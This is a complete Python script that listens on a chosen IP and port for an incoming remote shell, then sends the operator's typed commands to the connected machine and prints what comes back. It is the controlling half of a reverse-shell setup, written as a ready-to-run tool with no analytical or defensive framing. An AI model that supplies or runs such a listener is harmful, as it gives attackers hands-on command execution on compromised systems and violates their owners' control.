import argparse
import socket
import sys

class shell:

    master = socket.socket()
    host = "0.0.0.0"
    port = 80

    def __init__(self, host, port):
        self.host = host
        self.port = port

    def bind(self):
        self.master.bind((self.host, self.port))
        self.master.listen(1)
        slave, address = self.master.accept()
        while True:
            print(">", end=" ")
            command = input()
            slave.send(command.encode())
            if command == "exit":
                # Master should expect a final message, then break
                output = slave.recv(5000)  # Receive the "Exiting shell." message
                print(output.decode())
                break  # Break out of the master's loop

            # Only attempt to receive output if a command was sent
            output = slave.recv(5000)
            print(output.decode())


def main():
    """
    Main function to parse arguments and start the shell.
    """
    parser = argparse.ArgumentParser(
        description="A tool that listens for a remote shell"
    )
    parser.add_argument('-ip', '--ip',
                        type=str,
                        required=True,
                        help="Host address for the shell to listen to"
                        )
    parser.add_argument('-p', '--port',
                        type=int,
                        required=True,
                        help="Port number for the shell to listen to")

    args = parser.parse_args()

    # Check if arguments are correctly parsed.
    # The 'Namespace' object will have 'ip' and 'port' attributes.
    if hasattr(args, 'ip') and hasattr(args, 'port'):
        shell_instance = shell(args.ip, args.port)
        shell_instance.bind()
    else:
        print("[!] Failed to parse arguments. 'ip' or 'port' attributes missing.")
        sys.exit(1)


if __name__ == "__main__":
    main()


